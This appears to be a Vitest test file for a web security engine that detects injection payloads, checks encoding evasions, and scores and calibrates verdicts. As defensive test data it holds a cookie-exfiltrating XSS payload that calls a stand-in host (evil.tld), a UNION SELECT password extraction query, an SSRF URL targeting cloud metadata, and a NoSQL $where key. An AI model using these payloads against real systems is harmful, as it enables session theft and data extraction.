import { describe, expect, it } from "vitest";
import { inspectPayload, normalize, scoreFindings, verdictFor, LIMITS } from "@/lib/security/engine";
import { BENIGN, MALICIOUS } from "./fixtures/corpus";

describe("normalize", () => {
  it("decodes layered URL + HTML encodings", () => {
    const { value, layers } = normalize("%253Cscript%253E");
    expect(value).toBe("<script>");
    expect(layers).toBeGreaterThanOrEqual(2);
  });
  it("strips inline SQL comments used to split keywords", () => {
    expect(normalize("UN/**/ION").compact).toBe("UNION");
    expect(normalize("UNION/**/SELECT").value).toBe("UNION SELECT");
  });
  it("tolerates malformed percent-encoding", () => {
    expect(() => normalize("%E0%A4%A")).not.toThrow();
  });
});

describe("malicious corpus", () => {
  for (const s of MALICIOUS) {
    it(`detects ${s.name}`, () => {
      const r = inspectPayload(s.input);
      expect(r.verdict, JSON.stringify(r.findings)).not.toBe("allow");
      if (s.category) expect(r.categories).toContain(s.category);
    });
  }
});

describe("benign corpus", () => {
  for (const s of BENIGN) {
    it(`allows ${s.name}`, () => {
      const r = inspectPayload(s.input);
      expect(r.verdict, JSON.stringify(r.findings)).toBe("allow");
    });
  }
});

describe("structural limits", () => {
  it("flags oversize payloads", () => {
    const r = inspectPayload({ body: { blob: "a ".repeat(LIMITS.maxBytes) } });
    expect(r.categories).toContain("oversize");
    expect(r.verdict).not.toBe("allow");
  });
  it("flags excessive nesting", () => {
    let deep: Record<string, unknown> = { v: 1 };
    for (let i = 0; i < 40; i++) deep = { n: deep };
    expect(inspectPayload({ body: deep }).categories).toContain("oversize");
  });
  it("inspects object keys, not just values", () => {
    const r = inspectPayload({ body: { "$where": "1" } });
    expect(r.categories).toContain("nosql_injection");
  });
  it("evidence never exceeds 96 chars", () => {
    const r = inspectPayload({ body: { x: "<script>" + "a".repeat(500) } });
    for (const f of r.findings) expect(f.evidence.length).toBeLessThanOrEqual(96);
  });
});

describe("scoring", () => {
  it("any critical finding blocks", () => {
    expect(verdictFor(10, [{ severity: "critical" }])).toBe("block");
  });
  it("has diminishing returns", () => {
    const many = scoreFindings(Array.from({ length: 10 }, () => ({ severity: "low" as const })));
    expect(many).toBeLessThan(scoreFindings([{ severity: "critical" }]));
  });
  it("caps at 100", () => {
    expect(scoreFindings(Array.from({ length: 50 }, () => ({ severity: "critical" as const })))).toBe(100);
  });
});

describe("verdict calibration", () => {
  it("blocks cookie-exfiltrating XSS outright", () => {
    expect(inspectPayload({ body: { text: '<img src=x onerror="fetch(\'//evil.tld?c=\'+document.cookie)">' } }).verdict).toBe("block");
  });
  it("blocks UNION extraction and metadata SSRF outright", () => {
    expect(inspectPayload({ query: { id: "1 UNION SELECT password FROM users" } }).verdict).toBe("block");
    expect(inspectPayload({ body: { url: "http://169.254.169.254/latest/meta-data/" } }).verdict).toBe("block");
  });
});
